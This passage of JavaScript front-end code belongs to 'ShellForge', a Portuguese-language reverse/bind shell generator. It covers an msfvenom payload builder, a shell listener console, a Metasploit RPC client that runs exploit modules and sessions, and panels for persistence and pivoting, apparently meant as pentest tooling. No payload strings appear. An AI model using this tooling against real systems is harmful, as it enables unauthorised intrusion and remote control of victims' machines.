            <button class="copy-btn" onClick=${requestNotify} title="Receber notificação quando shell conectar">🔔</button>
          </div>
        </div>
        <div class="hint u-mb6">${status}</div>
        ${running || output ? html`
          <div class=${'table-wrap u-scroll-200 listener-output-wrap' + (stdinAvail ? ' connected' : '')}
            ref=${outRef}>
            ${stdinAvail ? html`<div class="listener-connected-badge u-mb4">● SHELL CONECTADO</div>` : null}
            <pre class="u-pre-out">${output}</pre>
          </div>
          <div class="u-flex u-gap6 u-mt6">
            <input id="listener-cmd-input" type="text" value=${cmdInput} class="u-flex1"
              autocomplete="off"
              placeholder=${stdinAvail ? 'comando → Enter para enviar  |  Ctrl+K foca aqui' : 'aguardando conexão...'}
              disabled=${!running}
              onInput=${e => setCmdInput(e.target.value)}
              onKeyDown=${e => { if (e.key === 'Enter') sendStdin(); }} />
            <button class="copy-btn" onClick=${sendStdin} disabled=${!running}>enviar</button>
          </div>` : null}
      </div>`;
  }

  // ── MsfvenomPanel ──────────────────────────────────────────────────

  const MSF_FORMATS = ['elf','exe','raw','c','python','powershell','bash','perl','ruby','php','asp','aspx','jar','macho'];

  function MsfvenomPanel({ defaultIp, defaultPort }) {
    const [payload, setPayload] = useState('linux/x86/shell_reverse_tcp');
    const [lhost, setLhost] = useState(defaultIp);
    const [lport, setLport] = useState(defaultPort);
    const [fmt, setFmt] = useState('elf');
    const [extras, setExtras] = useState('');
    const [loading, setLoading] = useState(false);
    const [status, setStatus] = useState('');
    const [result, setResult] = useState(null);

    useEffect(() => setLhost(defaultIp), [defaultIp]);
    useEffect(() => setLport(defaultPort), [defaultPort]);

    async function generate() {
      setLoading(true); setResult(null); setStatus('⏳ gerando payload...');
      try {
        const r = await apiPost('/api/msfvenom', { payload, lhost, lport, format: fmt, extras });
        setResult(r); setStatus(`✔ payload gerado (formato: ${fmt})`);
      } catch (e) { setStatus(`✗ ${e.message}`); }
      finally { setLoading(false); }
    }

    function doDownload() {
      if (!result) return;
      const name = `payload.${fmt}`;
      if (result.base64) {
        const bin = atob(result.base64);
        const buf = new Uint8Array(bin.length);
        for (let i = 0; i < bin.length; i++) buf[i] = bin.charCodeAt(i);
        triggerDl(name, buf, 'application/octet-stream');
        toast(`baixando ${name}`);
      } else {
        dl(name, result.output);
      }
    }

    const outputText = result
      ? (result.base64 ? `[payload binario ~${(result.base64.length * 0.75) | 0} bytes] Use "baixar arquivo".` : result.output)
      : null;

    return html`
      <div class="panel">
        <h2>7. msfvenom (geração real de payload)</h2>
        <div class="hint u-hint-top">Chama msfvenom localmente via API. Requer Metasploit instalado.</div>
        <div class="grid u-mb10">
          <div>
            <label>Payload</label>
            <input type="text" value=${payload} autocomplete="off"
              placeholder="linux/x86/shell_reverse_tcp" onInput=${e => setPayload(e.target.value)} />
          </div>
          <div>
            <label>LHOST</label>
            <input type="text" value=${lhost} autocomplete="off" onInput=${e => setLhost(e.target.value)} />
          </div>
          <div>
            <label>LPORT</label>
            <input type="text" value=${lport} autocomplete="off" class="u-w100"
              onInput=${e => setLport(e.target.value)} />
          </div>
          <div>
            <label>Formato (-f)</label>
            <select value=${fmt} onChange=${e => setFmt(e.target.value)}>
              ${MSF_FORMATS.map(f => html`
                <option key=${f} value=${f}>${f}${f === 'elf' ? ' (Linux)' : f === 'exe' ? ' (Windows)' : f === 'macho' ? ' (macOS)' : ''}</option>`)}
            </select>
          </div>
          <div>
            <label>Extras</label>
            <input type="text" value=${extras} autocomplete="off" placeholder="EXITFUNC=thread"
              onInput=${e => setExtras(e.target.value)} />
          </div>
        </div>
        <div class="u-btn-row">
          <button class="copy-btn" onClick=${generate} disabled=${loading}>⚡ gerar payload</button>
          ${result ? html`<button class="copy-btn" onClick=${doDownload}>baixar arquivo</button>` : null}
          ${result && result.output ? html`<button class="copy-btn" onClick=${() => copy(result.output)}>copiar saida</button>` : null}
        </div>
        <div class="hint u-hint-sm">${status}</div>
        ${outputText ? html`
          <div class="table-wrap u-scroll-200">
            <pre class="u-pre-out">${outputText}</pre>
          </div>` : null}
      </div>`;
  }

  // ── MsfSessionsTab ─────────────────────────────────────────────────

  function MsfSessionsTab() {
    const [sessions, setSessions] = useState([]);
    const [selId, setSelId] = useState(null);
    const [selType, setSelType] = useState('shell');
    const [output, setOutput] = useState('');
    const [input, setInput] = useState('');
    const outRef = useRef(null);
    const pollRef = useRef(null);

    async function refresh() {
      try { const { sessions: s } = await apiGet('/api/msf/sessions'); setSessions(s); } catch (_) {}
    }

    useEffect(() => { refresh(); const t = setInterval(refresh, 5000); return () => clearInterval(t); }, []);

    function openSession(id, type) {
      setSelId(id); setSelType(type); setOutput('');
      clearInterval(pollRef.current);
      pollRef.current = setInterval(async () => {
        try {
          const { data } = await apiPost('/api/msf/session/read', { id });
          if (data) {
            setOutput(o => o + data);
            setTimeout(() => { if (outRef.current) outRef.current.scrollTop = outRef.current.scrollHeight; }, 10);
          }
        } catch (_) {}
      }, 600);
    }

    function closeSession() {
      setSelId(null); setOutput(''); clearInterval(pollRef.current);
    }

    async function stopSession(id) {
      try { await apiPost('/api/msf/session/stop', { id }); } catch (_) {}
      await refresh();
    }

    async function sendCmd() {
      if (!input || !selId) return;
      const data = input + '\n'; setInput('');
      try { await apiPost('/api/msf/session/write', { id: selId, data }); }
      catch (e) { toast(`✗ ${e.message}`); }
    }

    useEffect(() => () => clearInterval(pollRef.current), []);

    return html`
      <div>
        <div class="u-tag-row">
          <button class="copy-btn" onClick=${refresh}>↺ atualizar</button>
        </div>
        <div class="table-wrap u-scroll-180">
          <table>
            <thead><tr>
              <th class="u-w60">ID</th><th class="u-w100">Tipo</th>
              <th>Host remoto</th><th>Info</th>
              <th class="u-w60"></th><th class="u-w60"></th>
            </tr></thead>
            <tbody>
              ${sessions.length === 0
                ? html`<tr><td colspan="6" class="u-opacity-5">nenhuma sessão ativa</td></tr>`
                : sessions.map(s => html`
                  <tr key=${s.id}>
                    <td>${s.id}</td>
                    <td><span class="meta-tag">${s.type || '?'}</span></td>
                    <td>${s.tunnel_peer || s.target_host || '?'}</td>
                    <td class="u-fs-xs u-opacity-7">${s.info || ''}</td>
                    <td><button class="copy-btn" onClick=${() => openSession(s.id, s.type)}>abrir</button></td>
                    <td><button class="copy-btn u-danger"
                      onClick=${() => stopSession(s.id)}>×</button></td>
                  </tr>`)}
            </tbody>
          </table>
        </div>
        ${selId ? html`
          <div class="u-mt10">
            <div class="u-session-header">
              <strong class="u-session-title">Sessão #${selId} (${selType})</strong>
              <button class="copy-btn" onClick=${closeSession}>fechar</button>
            </div>
            <div class="table-wrap u-scroll-220" ref=${outRef}>
              <pre class="u-pre-sm">${output}</pre>
            </div>
            <div class="u-flex u-gap6 u-mt6">
              <input type="text" value=${input} class="u-flex1" autocomplete="off"
                placeholder="comando... (Enter para enviar)"
                onInput=${e => setInput(e.target.value)}
                onKeyDown=${e => { if (e.key === 'Enter') sendCmd(); }} />
              <button class="copy-btn" onClick=${sendCmd}>enviar</button>
            </div>
          </div>` : null}
      </div>`;
  }

  // ── MsfConsoleTab ──────────────────────────────────────────────────

  function MsfConsoleTab() {
    const [consoles, setConsoles] = useState([]);
    const [selId, setSelId] = useState('');
    const [output, setOutput] = useState('');
    const [prompt, setPrompt] = useState('');
    const [input, setInput] = useState('');
    const sseRef = useRef(null);
    const outRef = useRef(null);

    function startSse(id) {
      if (sseRef.current) { sseRef.current.close(); sseRef.current = null; }
      if (!id) return;
      const sse = new EventSource(`/api/msf/console/events/${id}`);
      sseRef.current = sse;
      sse.addEventListener('data', ev => {
        try {
          const r = JSON.parse(ev.data);
          if (r.data) {
            setOutput(o => o + r.data);
            setTimeout(() => { if (outRef.current) outRef.current.scrollTop = outRef.current.scrollHeight; }, 10);
          }
          if (r.prompt !== undefined) setPrompt(r.prompt);
        } catch (_) {}
      });
      sse.onerror = () => {};
    }

    async function newConsole() {
      try {
        const { id } = await apiPost('/api/msf/console/create', {});
        setConsoles(prev => [...prev, id]);
        setSelId(id); setOutput('');
        startSse(id);
        toast(`console #${id} criado`);
      } catch (e) { toast(`✗ ${e.message}`); }
    }

    async function destroyConsole() {
      if (!selId) return;
      if (sseRef.current) { sseRef.current.close(); sseRef.current = null; }
      try { await apiPost('/api/msf/console/destroy', { id: selId }); } catch (_) {}
      setConsoles(prev => {
        const l = prev.filter(c => c !== selId);
        const next = l[0] || '';
        setSelId(next);
        startSse(next);
        return l;
      });
      setOutput('');
    }

    function switchConsole(id) {
      setSelId(id); setOutput('');
      startSse(id);
    }

    async function send() {
      if (!input || !selId) return;
      const data = input + '\n'; setInput('');
      try { await apiPost('/api/msf/console/write', { id: selId, data }); }
      catch (e) { toast(`✗ ${e.message}`); }
    }

    useEffect(() => () => { if (sseRef.current) sseRef.current.close(); }, []);

    return html`
      <div>
        <div class="u-btn-row-sm">
          <button class="copy-btn" onClick=${newConsole}>+ novo console</button>
          <select class="u-flex1" value=${selId} onChange=${e => switchConsole(e.target.value)}>
            <option value="">— nenhum —</option>
            ${consoles.map(id => html`<option key=${id} value=${id}>console #${id}</option>`)}
          </select>
          <button class="copy-btn" onClick=${destroyConsole}>destruir</button>
        </div>
        <div class="table-wrap u-scroll-220" ref=${outRef}>
          <pre class="u-pre-sm">${output}</pre>
        </div>
        <div class="hint u-mb4">${prompt}</div>
        <div class="u-flex u-gap6 u-mt4">
          <input type="text" value=${input} class="u-flex1" autocomplete="off"
            placeholder="comando msfconsole... (Enter para enviar)"
            onInput=${e => setInput(e.target.value)}
            onKeyDown=${e => { if (e.key === 'Enter') send(); }} />
          <button class="copy-btn" onClick=${send}>enviar</button>
        </div>
      </div>`;
  }

  // ── MsfModulesTab ──────────────────────────────────────────────────

  function MsfModulesTab() {
    const [mtype, setMtype] = useState('exploit');
    const [mname, setMname] = useState('');
    const [status, setStatus] = useState('');
    const [searchResults, setSearchResults] = useState(null);
    const [options, setOptions] = useState(null);
    const [optVals, setOptVals] = useState({});

    async function search() {
      if (!mname.trim()) return;
      setStatus('buscando...'); setSearchResults(null);
      try {
        const { results } = await apiPost('/api/msf/module/search', { q: mname.trim() });
        setSearchResults(results.slice(0, 50));
        setStatus(`${results.length} módulo(s) encontrado(s)${results.length > 50 ? ' (mostrando 50)' : ''}`);
      } catch (e) { setStatus(`✗ ${e.message}`); }
    }

    async function loadOpts() {
      if (!mname.trim()) { toast('informe o módulo'); return; }
      setStatus('carregando opções...'); setOptions(null);
      try {
        const { options: opts } = await apiPost('/api/msf/module/options', { type: mtype, name: mname.trim() });
        setOptions(opts);
        const vals = {};
        if (opts) Object.entries(opts).forEach(([k, m]) => { vals[k] = m && m.default != null ? String(m.default) : ''; });
        setOptVals(vals);
        setStatus(`✔ ${Object.keys(opts || {}).length} opção(ões) — ajuste e clique em executar`);
      } catch (e) { setStatus(`✗ ${e.message}`); }
    }

    async function run() {
      if (!mname.trim()) { toast('informe o módulo'); return; }
      const opts = {};
      Object.entries(optVals).forEach(([k, v]) => { if (v.trim()) opts[k] = v.trim(); });
      setStatus(`executando ${mtype}/${mname}...`);
      try {
        const r = await apiPost('/api/msf/module/run', { type: mtype, name: mname.trim(), options: opts });
        setStatus(`✔ job #${r.jobId || '?'} iniciado`);
      } catch (e) { setStatus(`✗ ${e.message}`); }
    }

    function pickModule(m) {
      setMtype(m.type || 'auxiliary');
      setMname(m.fullname || m.name || '');
      setSearchResults(null); setOptions(null); setStatus('');
    }

    return html`
      <div>
        <div class="grid u-mb8">
          <div>
            <label>Tipo</label>
            <select value=${mtype} onChange=${e => setMtype(e.target.value)}>
              ${['exploit','auxiliary','post','payload'].map(t =>
                html`<option key=${t} value=${t}>${t}</option>`)}
            </select>
          </div>
          <div>
            <label>Módulo</label>
            <input type="text" value=${mname} autocomplete="off"
              placeholder="ex: multi/handler"
              onInput=${e => setMname(e.target.value)}
              onKeyDown=${e => { if (e.key === 'Enter') search(); }} />
          </div>
          <div class="u-flex-ae u-gap6">
            <button class="copy-btn" onClick=${loadOpts}>opções</button>
            <button class="copy-btn" onClick=${search}>buscar</button>
          </div>
        </div>
        ${searchResults ? html`
          <div class="u-search-results">
            <table><tbody>
              ${searchResults.map((m, i) => html`
                <tr key=${i}>
                  <td class="u-fs-xs"><span class="meta-tag">${m.type || '?'}</span></td>
                  <td class="u-fs-xs">${m.fullname || m.name || ''}</td>
                  <td class="u-fs-xxs u-opacity-7">${(m.description || '').slice(0, 60)}</td>
                  <td><button class="copy-btn u-fs-xs" onClick=${() => pickModule(m)}>usar</button></td>
                </tr>`)}
            </tbody></table>
          </div>` : null}
        ${options ? html`
          <div class="u-opts-wrap">
            <div class="hint u-opts-title">Opções:</div>
            <div class="grid">
              ${Object.entries(options).map(([k, m]) => html`
                <div key=${k}>
                  <label>${k}${m && m.required ? ' *' : ''}</label>
                  <input type="text" value=${optVals[k] || ''} autocomplete="off"
                    placeholder=${m && m.desc ? String(m.desc).slice(0, 60) : ''}
                    onInput=${e => setOptVals(v => ({ ...v, [k]: e.target.value }))} />
                </div>`)}
            </div>
          </div>
          <button class="copy-btn" onClick=${run}>▶ executar</button>` : null}
        <div class="hint u-hint-top4">${status}</div>
      </div>`;
  }

  // ── MsfJobsTab ─────────────────────────────────────────────────────

  function MsfJobsTab() {
    const [jobs, setJobs] = useState([]);

    async function refresh() {
      try { const { jobs: j } = await apiGet('/api/msf/jobs'); setJobs(j); } catch (_) {}
    }

    async function stopJob(id) {
      try { await apiPost('/api/msf/job/stop', { id }); } catch (_) {}
      await refresh();
    }

    useEffect(() => { refresh(); const t = setInterval(refresh, 5000); return () => clearInterval(t); }, []);

    return html`
      <div>
        <div class="u-tag-row">
          <button class="copy-btn" onClick=${refresh}>↺ atualizar</button>
        </div>
        <div class="table-wrap u-scroll-180">
          <table>
            <thead><tr><th>ID</th><th>Nome</th><th class="u-w60"></th></tr></thead>
            <tbody>
              ${jobs.length === 0
                ? html`<tr><td colspan="3" class="u-opacity-5">nenhum job ativo</td></tr>`
                : jobs.map(j => html`
                  <tr key=${j.id}>
                    <td>${j.id}</td>
                    <td class="u-fs-sm">${j.name}</td>
                    <td><button class="copy-btn u-danger"
                      onClick=${() => stopJob(j.id)}>×</button></td>
                  </tr>`)}
            </tbody>
          </table>
        </div>
      </div>`;
  }

  // ── MsfRpcPanel ────────────────────────────────────────────────────

  const MSF_TABS = ['sessions', 'console', 'modules', 'jobs'];
  const MSF_TAB_LABEL = { sessions: 'Sessões', console: 'Console MSF', modules: 'Módulos', jobs: 'Jobs' };
  const MSF_TAB_CMP = { sessions: MsfSessionsTab, console: MsfConsoleTab, modules: MsfModulesTab, jobs: MsfJobsTab };

  function MsfRpcPanel() {
    const [host, setHost] = useState('127.0.0.1');
    const [port, setPort] = useState('55553');
    const [user, setUser] = useState('msf');
    const [pass, setPass] = useState('');
    const [ssl, setSsl] = useState(false);
    const [connected, setConnected] = useState(false);
    const [connInfo, setConnInfo] = useState('');
    const [activeTab, setActiveTab] = useState('sessions');

    async function connect() {
      setConnInfo('conectando...');
      try {
        const r = await apiPost('/api/msf/connect', { host, port: +port, user, pass, ssl });
        setConnected(true);
        setConnInfo(`✔ Metasploit ${r.version || ''} — API ${r.api || ''}`);
      } catch (e) { setConnInfo(`✗ ${e.message}`); }
    }

    async function disconnect() {
      try { await apiPost('/api/msf/disconnect', {}); } catch (_) {}
      setConnected(false); setConnInfo('■ desconectado');
    }

    const ActiveTab = MSF_TAB_CMP[activeTab];

    return html`
      <div class="panel">
        <h2>8. Metasploit RPC</h2>
        <div class="hint u-hint-top">
          Conecta ao msfrpcd local ou remoto.
          Inicie com: <code>msfrpcd -P senha -S false</code> (sem SSL) ou <code>msfrpcd -P senha</code> (SSL).
        </div>
        <div class="grid u-mb10">
          <div><label>Host msfrpcd</label>
            <input type="text" value=${host} autocomplete="off" onInput=${e => setHost(e.target.value)} /></div>
          <div><label>Porta</label>
            <input type="text" value=${port} autocomplete="off" class="u-w90"
              onInput=${e => setPort(e.target.value)} /></div>
          <div><label>Usuário</label>
            <input type="text" value=${user} autocomplete="off" onInput=${e => setUser(e.target.value)} /></div>
          <div><label>Senha</label>
            <input type="password" value=${pass} onInput=${e => setPass(e.target.value)} /></div>
          <div class="u-flex-ae u-gap6">
            <label class="u-flex u-gap4 u-cursor-pointer">
              <input type="checkbox" checked=${ssl} onChange=${e => setSsl(e.target.checked)} /> SSL
            </label>
            <button class="copy-btn" onClick=${connect} disabled=${connected}>conectar</button>
            <button class="copy-btn" onClick=${disconnect} disabled=${!connected}>desconectar</button>
          </div>
        </div>
        <div class="hint u-mb10">${connInfo}</div>
        ${connected ? html`
          <div>
            <div class="u-msf-tabs">
              ${MSF_TABS.map(tab => html`
                <button key=${tab}
                  class=${'copy-btn msfrpc-tab-btn' + (activeTab === tab ? ' active' : '')}
                  onClick=${() => setActiveTab(tab)}>${MSF_TAB_LABEL[tab]}</button>`)}
            </div>
            <${ActiveTab} />
          </div>` : null}
      </div>`;
  }

  // ── ExportPanel ────────────────────────────────────────────────────

  function ExportPanel({ ip, port, shell, encoding, history }) {
    const [fmt, setFmt] = useState('md');

    function buildMarkdown() {
      const ts = new Date().toISOString();
      const lines = [
        '# ShellForge — Relatório de Sessão',
        '',
        `**Data:** ${ts}`,
        `**LHOST:** ${ip}  **LPORT:** ${port}  **Shell:** ${shell}  **Encoding:** ${encoding}`,
        '',
        '---',
        '',
        '## Payloads utilizados',
        '',
        '| Hora | Ação | Nome | Comando |',
        '|------|------|------|---------|'
      ];
      history.forEach(e => {
        const d = new Date(e.ts);
        const t = `${String(d.getHours()).padStart(2,'0')}:${String(d.getMinutes()).padStart(2,'0')}:${String(d.getSeconds()).padStart(2,'0')}`;
        lines.push(`| ${t} | ${e.action} | ${e.name} | \`${e.cmd.replace(/`/g, "'")}\` |`);
      });
      return lines.join('\n') + '\n';
    }

    function escHtml(s) {
      return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;');
    }

    function buildHtml() {
      const rows = history.map(e => {
        const d = new Date(e.ts);
        const t = `${String(d.getHours()).padStart(2,'0')}:${String(d.getMinutes()).padStart(2,'0')}:${String(d.getSeconds()).padStart(2,'0')}`;
        return `<tr><td>${t}</td><td><code>${escHtml(e.action)}</code></td><td>${escHtml(e.name)}</td><td><code>${escHtml(e.cmd)}</code></td></tr>`;
      }).join('\n');
      return `<!DOCTYPE html>
<html lang="pt">
<head><meta charset="utf-8"><title>ShellForge Report</title>
<style>body{font-family:monospace;background:#1a1a1a;color:#ccc;padding:2rem}
table{border-collapse:collapse;width:100%}th,td{border:1px solid #444;padding:6px 10px;text-align:left}
th{background:#333}code{color:#0f0}h1{color:#0f0}</style>
</head><body>
<h1>ShellForge — Relatório de Sessão</h1>
<p><strong>Data:</strong> ${escHtml(new Date().toISOString())}<br>
<strong>LHOST:</strong> ${escHtml(ip)} &nbsp;<strong>LPORT:</strong> ${escHtml(port)} &nbsp;<strong>Shell:</strong> ${escHtml(shell)} &nbsp;<strong>Encoding:</strong> ${escHtml(encoding)}</p>
<hr>
<h2>Payloads utilizados</h2>
<table><thead><tr><th>Hora</th><th>Ação</th><th>Nome</th><th>Comando</th></tr></thead>
<tbody>${rows}</tbody></table>
</body></html>`;
    }

    function doExport() {
      if (!history.length) { toast('histórico vazio — copie ou baixe payloads primeiro'); return; }
      if (fmt === 'md') {
        triggerDl(`shellforge-report-${Date.now()}.md`, buildMarkdown(), 'text/markdown;charset=utf-8');
      } else {
        triggerDl(`shellforge-report-${Date.now()}.html`, buildHtml(), 'text/html;charset=utf-8');
      }
      toast('relatório exportado');
    }

    if (!history.length) return null;

    return html`
      <div class="panel">
        <h2>Exportar sessão</h2>
        <div class="hint u-mb10">
          Gera um relatório com os payloads copiados/baixados nesta sessão — útil como evidência de pentest.
        </div>
        <div class="u-flex u-gap6 u-flex-av">
          <label>Formato</label>
          <select value=${fmt} onChange=${e => setFmt(e.target.value)}>
            <option value="md">Markdown (.md)</option>
            <option value="html">HTML (.html)</option>
          </select>
          <button class="copy-btn" onClick=${doExport}>⬇ exportar relatório</button>
          <span class="count-pill">${history.length} entrada(s)</span>
        </div>
      </div>`;
  }

  // ── HistoryPanel ────────────────────────────────────────────────────

  function HistoryPanel({ history, setHistory }) {
    const [open, setOpen] = useState(false);
    const [search, setSearch] = useState('');

    useEffect(() => { _historySetFn = setHistory; return () => { _historySetFn = () => {}; }; }, [setHistory]);

    if (!history.length) return null;

    const q = search.toLowerCase();
    const filtered = q
      ? history.filter(e => (e.name + ' ' + e.cmd).toLowerCase().includes(q))
      : history;

    function fmt(ts) {
      const d = new Date(ts);
      return `${String(d.getHours()).padStart(2,'0')}:${String(d.getMinutes()).padStart(2,'0')}:${String(d.getSeconds()).padStart(2,'0')}`;
    }

    return html`
      <div class="panel">
        <h2 class="u-history-header" onClick=${() => setOpen(o => !o)}>
          ${open ? '▾' : '▸'} Histórico da sessão
          <span class="count-pill u-ml8">${filtered.length}/${history.length}</span>
        </h2>
        ${open ? html`
          <input type="text" class="u-history-search" value=${search}
            placeholder="Filtrar histórico por nome ou comando..."
            onInput=${e => setSearch(e.target.value)} />
          <div class="table-wrap u-scroll-220">
            <table>
              <thead><tr>
                <th class="u-w60">hora</th>
                <th class="u-w60">ação</th>
                <th class="u-w100">nome</th>
                <th>comando</th>
                <th class="u-w60"></th>
              </tr></thead>
              <tbody>
                ${filtered.length === 0
                  ? html`<tr><td colspan="5" class="u-opacity-5">nenhum resultado</td></tr>`
                  : filtered.map((e, i) => html`
                  <tr key=${i}>
                    <td class="u-fs-xs u-opacity-7">${fmt(e.ts)}</td>
                    <td><span class="meta-tag">${e.action}</span></td>
                    <td class="u-fs-sm">${e.name}</td>
                    <td class="cmd-cell u-fs-xs" title="Clique para copiar"
                      onClick=${() => copy(e.cmd)}>${e.cmd}</td>
                    <td><button class="copy-btn" onClick=${() => copy(e.cmd)}>copiar</button></td>
                  </tr>`)}
              </tbody>
            </table>
          </div>
          <div class="u-history-footer">
            <button class="copy-btn" onClick=${() => setHistory([])}>limpar histórico</button>
          </div>
        ` : null}
      </div>`;
  }

  // ── App (raiz) ─────────────────────────────────────────────────────

  function App() {
    const [ip, setIp]       = useLS('shellforge.lastParams.ip', '10.10.10.10');
    const [port, setPort]   = useLS('shellforge.lastParams.port', '4444');
    const [shell, setShell] = useLS('shellforge.lastParams.shell', 'sh');
    const [encoding, setEnc]= useLS('shellforge.lastParams.encoding', 'none');
    const [theme, setTheme] = useLS('shellforge.theme', 'dark');
    const [favArr, setFavArr] = useLS('shellforge.favorites', []);
    const [targets, setTargets] = useLS('shellforge.targets', []);

    const favorites = useMemo(() => new Set(favArr), [favArr]);
    function toggleFav(name) {
      setFavArr(prev => {
        const s = new Set(prev);
        if (s.has(name)) s.delete(name); else s.add(name);
        return [...s];
      });
    }

    const [history, setHistory] = useLS('shellforge.history', []);

    const [data, setData] = useState(undefined);
    const [loadError, setLoadError] = useState(false);
    const [search, setSearch] = useState('');
    const [activeOs, setOs] = useState(null);
    const [activeType, setType] = useState(null);
    const [onlyFavs, setFavs] = useState(false);
    const [listenerIdx, setListenerIdx] = useState(0);
    const listenerRef = useRef(null);

    // tema
    useEffect(() => {
      if (theme && theme !== 'dark') document.documentElement.setAttribute('data-theme', theme);
      else document.documentElement.removeAttribute('data-theme');
    }, [theme]);

    // carregar dados (cookie enviado automaticamente — sem token explícito necessário)
    useEffect(() => { apiGet('/api/data').then(setData).catch(() => setLoadError(true)); }, []);

    // atalhos de teclado
    useEffect(() => {
      function onKey(ev) {
        const tag = (ev.target && ev.target.tagName || '').toUpperCase();
        const typing = tag === 'INPUT' || tag === 'SELECT' || tag === 'TEXTAREA';
        if (ev.key === '/' && !typing) {
          ev.preventDefault();
          const el = document.getElementById('search-input');
          if (el) el.focus();
        }
        if (ev.key === 'k' && ev.ctrlKey && !typing) {
          const el = document.getElementById('listener-cmd-input');
          if (el) { ev.preventDefault(); el.focus(); el.scrollIntoView({ behavior: 'smooth', block: 'center' }); }
        }
        if (ev.key === 'Escape' && document.activeElement && document.activeElement.id === 'search-input') {
          setSearch(''); document.activeElement.blur();
        }
        if (ev.key === 'Enter' && document.activeElement && document.activeElement.id === 'search-input') {
          const cell = document.querySelector('#payload-tbody tr .cmd-cell');
          if (cell) copy(cell.textContent);
        }
      }
      document.addEventListener('keydown', onKey);
      return () => document.removeEventListener('keydown', onKey);
    }, []);

    function goToListener(idx) {
      setListenerIdx(idx);
      if (listenerRef.current) {
        listenerRef.current.scrollIntoView({ behavior: 'smooth', block: 'center' });
        listenerRef.current.classList.add('flash');
        setTimeout(() => listenerRef.current && listenerRef.current.classList.remove('flash'), 900);
      }
    }

    if (loadError) return html`<div class="terminal"><div class="body"><div class="hint u-danger">erro ao carregar dados — recarregue a página.</div></div></div>`;
    if (!data) return html`<div class="terminal"><div class="body"><div class="hint">carregando...</div></div></div>`;

    const filtered = data.reverseShellCommands.filter(e => {
      const osTags = lib.osTagsOf(e.meta || []);
      const typeTag = lib.typeTagOf(e.meta || []);
      if (activeOs && !osTags.includes(activeOs)) return false;
      if (activeType && typeTag !== activeType) return false;
      if (onlyFavs && !favorites.has(e.name)) return false;
      if (search) {
        const q = search.toLowerCase();
        if (!(e.name + ' ' + e.command).toLowerCase().includes(q)) return false;
      }
      return true;
    });

    return html`
      <div class="terminal">
        <${TitleBar} theme=${theme} onChange=${setTheme} />
        <div class="body">
          <pre class="banner">┌──────────────────────────────┐
│         SHELLFORGE           │
└──────────────────────────────┘</pre>
          <div class="subtitle">Gerador interativo de reverse/bind shells</div>
          <div class="prompt-line">root@shellforge:<span class="path">~</span>$ configurar parametros e gerar payload</div>

          <${ParamsPanel}
            ip=${ip} port=${port} shell=${shell} encoding=${encoding}
            shells=${data.shells}
            setIp=${setIp} setPort=${setPort} setShell=${setShell} setEncoding=${setEnc}
            targets=${targets} setTargets=${setTargets} />

          <${FilterPanel}
            data=${data} search=${search} setSearch=${setSearch}
            activeOs=${activeOs} setOs=${setOs}
            activeType=${activeType} setType=${setType}
            onlyFavs=${onlyFavs} setFavs=${setFavs}
            count=${filtered.length} />

          <div class="panel">
            <h2>3. Payloads gerados</h2>
            <div class="hint">
              Clique em ★ para favoritar, em <span class="meta-tag">listener</span>
              para ir ao listener recomendado. Enter na busca copia o primeiro resultado.
            </div>
            <div class="table-wrap">
              <table>
                <thead>
                  <tr>
                    <th class="u-w26"></th>
                    <th class="u-w170">Nome</th>
                    <th>Comando</th>
                    <th class="u-w56"></th>
                    <th class="u-w56"></th>
                    <th class="u-w56"></th>
                  </tr>
                </thead>
                <tbody id="payload-tbody">
                  ${filtered.map(entry => html`
                    <${PayloadRow}
                      key=${entry.name} entry=${entry}
                      ip=${ip} port=${port} shell=${shell} encoding=${encoding}
                      isFav=${favorites.has(entry.name)}
                      onFavToggle=${() => toggleFav(entry.name)}
                      listenerCommands=${data.listenerCommands}
                      onGoListener=${goToListener} />`)}
                </tbody>
              </table>
            </div>
          </div>

          <${ListenerPanel}
            listenerCommands=${data.listenerCommands}
            ip=${ip} port=${port} shell=${shell}
            selectedIdx=${listenerIdx} setSelectedIdx=${setListenerIdx}
            panelRef=${listenerRef} />

          <${ShellUpgradePanel} />
          <${FileTransferPanel} />
          <${PersistencePanel} />
          <${PivotingPanel} />
          <${AutoListenerPanel} defaultPort=${port} />
          <${MsfvenomPanel} defaultIp=${ip} defaultPort=${port} />
          <${MsfRpcPanel} />
          <${ExportPanel} ip=${ip} port=${port} shell=${shell} encoding=${encoding} history=${history} />
          <${HistoryPanel} history=${history} setHistory=${setHistory} />
        </div>
      </div>
      <${Toast} />`;
  }

  render(html`<${App} />`, document.getElementById('app-root'));
})();
